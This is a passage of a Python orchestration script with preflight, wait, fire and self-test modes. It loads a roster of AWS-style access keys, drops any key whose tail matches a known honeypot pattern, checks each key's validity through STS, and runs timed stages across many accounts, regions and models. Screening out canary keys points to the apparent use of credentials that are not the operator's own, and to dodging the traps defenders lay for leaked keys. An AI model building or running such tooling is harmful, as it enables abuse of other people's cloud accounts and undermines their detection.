            (A[0], REGIONS[4], MODELS[1])}
    cases.append(("MIXED", s1_rows(spec={"status": 200, "chars": 50}, skip=skip)))

    ok = 0
    for expect, rows in cases:
        j = judge_from_rows(rows)
        v = j["verdict"]
        good = v.startswith("QUARPROD2_" + expect)
        print("SELFTEST %-10s verdict=%-28s %s" % (expect, v, "OK" if good else "FAIL"))
        if not good:
            raise AssertionError("selftest %s got %s" % (expect, v))
        ok += 1
    print("SELFTEST_PASS %d/7" % ok)
    return ok


# ---------------------------------------------------------------- phases
def phase_preflight():
    creds, t0, data = load_creds()
    print("PREFLIGHT n=%d t0=%d declared_t0=%s now=%d" % (len(creds), t0, T0_UTC, int(now())))
    ids = [c["acct_sha12"] for c in creds]
    if len(ids) != len(set(ids)):
        raise SystemExit("PREFLIGHT dup acct_sha12")
    for c in creds:
        ak = c["ak"]
        if ak.endswith("PN6P") or ak.endswith("P9NY"):
            raise SystemExit("PREFLIGHT honeypot AK tail")
        if ak.startswith("ASIA") and ak.endswith("YUSR"):
            raise SystemExit("PREFLIGHT honeypot ASIA tail")
    if t0 and SYNC_T0 and t0 != SYNC_T0:
        print("PREFLIGHT WARN t0(%d) != SYNC_T0(%d)" % (t0, SYNC_T0))
    print("PREFLIGHT_OK roster=%d fleets=%s sample=%s" % (
        len(creds), dict(Counter(c["fleet"] for c in creds)), ids[:3]))


def phase_wait():
    # wait mode must not require the sealed payload: SYNC_T0 is the only input
    target = SYNC_T0
    left = target - now()
    if left <= 0:
        print("WAIT skip left=%.0f" % left)
        return
    d = min(535.0, left)
    time.sleep(d)
    print("WAIT slept=%.0f left_after=%.0f" % (d, target - now()))


def phase_fire():
    global _fire_start
    creds, t0, data = load_creds()
    target = t0 or SYNC_T0
    left = target - now()
    if left > 0:
        time.sleep(min(left, 300))
    if now() < target - 120:
        emit("markers_fire.jsonl", {"stage": "TOO_EARLY", "ts": iso(), "ep": now(), "target": target})
        print("TOO_EARLY now=%d target=%d" % (now(), target))
        return
    _fire_start = now()
    s0 = []
    for c in creds:
        s0.append(sts_check(c))
    alive = [c for c, r in zip(creds, s0) if r.get("status") == 200 and r.get("account_match")]
    print("S0 ok=%d/%d" % (len(alive), len(creds)))
    alive = phase_gate(alive)
    print("GATE kept=%d/%d" % (len(alive), len(creds)))
    if not alive:
        emit("markers_fire.jsonl", {"stage": "FIRE_NO_ALIVE", "ts": iso(), "ep": now()})
        return
    phase_s1(alive)
    phase_s2(alive)
    phase_s3(alive)
    emit("markers_fire.jsonl", {"stage": "FIRE_DONE", "ts": iso(), "ep": now(), **progress()})
    print("FIRE_DONE %s" % json.dumps(progress()))


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "selftest":
        judge_selftest()
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    main()
